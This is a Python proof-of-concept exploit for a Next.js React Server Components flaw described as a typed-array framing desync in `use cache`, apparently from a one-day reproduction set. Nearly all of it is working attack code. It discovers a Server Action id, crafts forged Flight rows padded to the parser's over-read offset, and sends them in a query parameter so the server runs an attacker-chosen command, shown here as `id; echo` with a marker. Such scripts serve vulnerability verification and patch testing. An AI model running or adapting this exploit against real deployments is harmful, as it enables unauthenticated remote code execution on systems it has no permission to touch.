#!/usr/bin/env python3
"""GHSA-673q-mjm6-r5xr / CVE-2026-126187 -- Next.js `use cache` typed-array
framing desync leading to unauthenticated Server Action invocation (RCE).

The target application has a `use cache` function that returns multiple typed
arrays sharing one ArrayBuffer plus a caller-influenced value.  On the
vulnerable React Server Components runtime (bundled in Next.js 16.0.0 - 16.4.0)
the serializer transfers/detaches the shared buffer while emitting the first
view, so the second view is written with its length header but no payload.
When the cached stream is decoded again the parser over-reads the declared
length into the caller-supplied bytes and resumes parsing there.

This script places forged Flight protocol rows at that resume offset:

    6:["<command>"]                          bound Server Action arguments
    5:{"id":"<action id>","bound":"$@6"}     a real Server Action reference
    4:{"then":"$h5"}                         the cached value becomes a thenable

The page awaits the cached value, React loads the server reference, and the
`then` property is the real Server Action, which is called with the attacker's
bound argument.

Usage: python3 -I poc.py <host> <port>

Exit codes: 0 vulnerable (prints ONEDAY-PROOF), 1 not vulnerable, 2 error.
"""

import base64
import html
import http.client
import json
import os
import re
import secrets
import sys
import urllib.parse

OVERREAD = 8192          # byte length of the dropped second typed-array view
CHUNK_ID = "4"           # Flight chunk id of the caller-influenced value


def http_get(host, port, target, timeout=30.0):
    conn = http.client.HTTPConnection(host, port, timeout=timeout)
    try:
        conn.request(
            "GET",
            target,
            headers={"User-Agent": "oneday-poc/ghsa-673q-mjm6-r5xr", "Connection": "close"},
        )
        resp = conn.getresponse()
        body = resp.read()
        return resp.status, body
    finally:
        conn.close()


def discover_action_id(host, port, path):
    status, body = http_get(host, port, path)
    if status != 200:
        raise RuntimeError("GET %s returned HTTP %s" % (path, status))
    text = body.decode("utf-8", "replace")
    direct = re.search(r"\$ACTION_ID_([0-9a-fA-F]{40,})", text)
    if direct:
        return direct.group(1).lower()
    # Fallback: the id also ships in the client chunk that imports the action.
    for src in re.findall(r"<script[^>]+src=[\"']([^\"']+)[\"']", text):
        if src.startswith("http"):
            continue
        try:
            st, js_body = http_get(host, port, src)
        except Exception:
            continue
        if st != 200:
            continue
        js = js_body.decode("utf-8", "replace")
        ref = re.search(r"createServerReference[^\n]{0,200}?[\"']([0-9a-fA-F]{40,})[\"']", js)
        if ref:
            return ref.group(1).lower()
    raise RuntimeError("could not discover a Server Action id")


def build_blob(forged_rows, chunk_id=CHUNK_ID, overread=OVERREAD):
    """Place the forged Flight rows at the decoder's post-desync resume offset.

    The dropped view declares `overread` bytes.  Those bytes are consumed from
    the following stream: the annotation header (`<id>:o<hexlen>,`) plus the
    start of the attacker blob.  `resume_at` is a fixed point because the
    header length depends on the total blob length.
    """
    forged = forged_rows.encode("latin-1")
    length = overread + len(forged)
    resume_at = overread
    for _ in range(8):
        header = "%s:o%x," % (chunk_id, length)
        resume_at = overread - len(header)
        length = resume_at + len(forged)
    blob = bytearray(b"F" * length)
    blob[resume_at:resume_at + len(forged)] = forged
    return bytes(blob), resume_at


def make_forged_rows(action_id, chunk_id, action_args):
    return (
        "6:%s\n" % json.dumps(action_args, separators=(",", ":"))
        + '5:{"id":"%s","bound":"$@6"}\n' % action_id
        + '%s:{"then":"$h5"}\n' % chunk_id
    )


def extract_summary(page):
    match = re.search(r"<pre[^>]*>(.*?)</pre>", page, re.S)
    if not match:
        return None
    raw = re.sub(r"<!--.*?-->", "", match.group(1), flags=re.S).strip()
    try:
        return json.loads(html.unescape(raw))
    except Exception:
        return None


def main():
    if len(sys.argv) != 3:
        print("usage: python3 -I poc.py <host> <port>", file=sys.stderr)
        return 2
    host = sys.argv[1]
    try:
        port = int(sys.argv[2])
    except ValueError:
        print("port must be an integer", file=sys.stderr)
        return 2

    path = os.environ.get("POC_PATH", "/")
    marker = "ONEDAY-" + secrets.token_hex(8)
    command = "id; echo %s" % marker

    try:
        action_id = discover_action_id(host, port, path)
    except Exception as exc:
        print("error: %s" % exc, file=sys.stderr)
        return 2

    forged = make_forged_rows(action_id, CHUNK_ID, [command])
    blob, resume_at = build_blob(forged)
    encoded = urllib.parse.quote(base64.b64encode(blob).decode(), safe="")
    target = "%s?annotation=%s" % (path, encoded)

    try:
        status, body = http_get(host, port, target, timeout=60.0)
    except Exception as exc:
        print("error: request failed: %s" % exc, file=sys.stderr)
        return 2

    if status != 200:
        print("error: exploit request returned HTTP %s" % status, file=sys.stderr)
        return 2

    page = body.decode("utf-8", "replace")
    summary = extract_summary(page)
    if not isinstance(summary, dict) or "annotation" not in summary:
        print("error: page did not render the expected summary", file=sys.stderr)
        return 2

    annotation = summary.get("annotation")
    if isinstance(annotation, str) and marker in annotation:
        print("ONEDAY-PROOF: Server Action executed on target via Flight framing desync; "
              "command output: %r (action id %s, forged rows at offset %d)"
              % (annotation.strip(), action_id, resume_at))
        return 0

    if isinstance(annotation, str) and re.fullmatch(r"Uint8Array\(\d+\)", annotation):
        # The annotation stayed an opaque typed array: no desync, fixed build.
        print("not vulnerable: annotation stayed opaque (%s)" % annotation)
        return 1

    print("error: unexpected annotation value: %r" % (annotation,), file=sys.stderr)
    return 2


if __name__ == "__main__":
    sys.exit(main())
